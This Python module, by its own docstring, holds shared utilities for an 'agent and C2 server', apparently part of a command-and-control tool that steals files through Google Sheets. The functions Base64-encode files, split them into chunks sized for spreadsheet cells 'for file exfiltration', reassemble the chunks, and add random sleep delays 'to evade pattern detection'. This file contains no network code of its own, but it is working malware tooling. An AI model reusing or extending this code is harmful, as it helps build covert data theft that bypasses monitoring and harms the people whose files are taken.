"""
Utility functions shared between agent and C2 server
"""
import base64
import time
import random
import hashlib
import uuid
from datetime import datetime
from typing import Optional

from .config import JITTER_MIN, JITTER_MAX, CHUNK_SIZE


def generate_agent_id() -> str:
    """Generate unique agent identifier"""
    return str(uuid.uuid4())


def generate_session_id(file_path: str) -> str:
    """Generate unique session ID for file exfiltration"""
    timestamp = datetime.now().isoformat()
    unique = f"{file_path}_{timestamp}"
    return hashlib.md5(unique.encode()).hexdigest()[:12]


def generate_task_id() -> str:
    """Generate unique task identifier"""
    return f"task_{uuid.uuid4().hex[:8]}"


def get_timestamp() -> str:
    """Get current timestamp in ISO format"""
    return datetime.now().strftime('%Y-%m-%d %H:%M:%S')


def jitter_sleep():
    """Sleep with random jitter to evade pattern detection"""
    delay = random.uniform(JITTER_MIN, JITTER_MAX)
    time.sleep(delay)


def encode_file(file_path: str) -> str:
    """Encode file content to Base64"""
    with open(file_path, 'rb') as f:
        content = f.read()
    return base64.b64encode(content).decode('utf-8')


def decode_file(encoded_content: str) -> bytes:
    """Decode Base64 content to bytes"""
    return base64.b64decode(encoded_content)


def chunk_data(data: str, chunk_size: int = CHUNK_SIZE) -> list:
    """Split data into chunks for Google Sheets cells"""
    return [data[i:i + chunk_size] for i in range(0, len(data), chunk_size)]


def calculate_chunks(data_length: int, chunk_size: int = CHUNK_SIZE) -> int:
    """Calculate total number of chunks needed"""
    return (data_length + chunk_size - 1) // chunk_size


def get_file_hash(file_path: str) -> str:
    """Calculate SHA256 hash of file"""
    sha256 = hashlib.sha256()
    with open(file_path, 'rb') as f:
        for chunk in iter(lambda: f.read(4096), b''):
            sha256.update(chunk)
    return sha256.hexdigest()


def verify_chunk_integrity(chunks: list) -> tuple[bool, str]:
    """
    Verify if all chunks are present for reconstruction
    Returns: (is_complete, status_message)
    """
    if not chunks:
        return False, "No chunks received"

    total_chunks = chunks[0].get('Total_Chunks', 0)
    received_indexes = {chunk.get('Chunk_Index') for chunk in chunks}
    expected_indexes = set(range(total_chunks))

    if received_indexes != expected_indexes:
        missing = sorted(expected_indexes - received_indexes)
        return False, f"Missing chunks: {missing}"

    return True, "Complete"


def reconstruct_data(chunks: list) -> Optional[str]:
    """
    Reconstruct data from chunks
    Returns: Base64 encoded data string or None on error
    """
    try:
        sorted_chunks = sorted(chunks, key=lambda x: x.get('Chunk_Index', 0))
        return ''.join(chunk.get('Payload', '') for chunk in sorted_chunks)
    except Exception as e:
        print(f"[!] Reconstruction error: {e}")
        return None


def format_bytes(bytes_size: int) -> str:
    """Format bytes to human-readable string"""
    for unit in ['B', 'KB', 'MB', 'GB', 'TB']:
        if bytes_size < 1024.0:
            return f"{bytes_size:.2f} {unit}"
        bytes_size /= 1024.0
    return f"{bytes_size:.2f} PB"


def safe_sheet_access(func):
    """Decorator for safe Google Sheets API access with retry logic"""
    def wrapper(*args, **kwargs):
        from .config import MAX_RETRIES, RETRY_DELAY

        for attempt in range(MAX_RETRIES):
            try:
                return func(*args, **kwargs)
            except Exception as e:
                if attempt < MAX_RETRIES - 1:
                    print(f"[!] API error (attempt {attempt + 1}/{MAX_RETRIES}): {e}")
                    time.sleep(RETRY_DELAY)
                else:
                    print(f"[!] API failed after {MAX_RETRIES} attempts: {e}")
                    raise
    return wrapper


def get_service_account_email(credentials_path: str) -> str:
    """
    Extract service account email from credentials JSON

    Args:
        credentials_path: Path to service account JSON file

    Returns:
        Service account email address
    """
    import json
    with open(credentials_path, 'r') as f:
        creds = json.load(f)
    return creds.get('client_email', '')
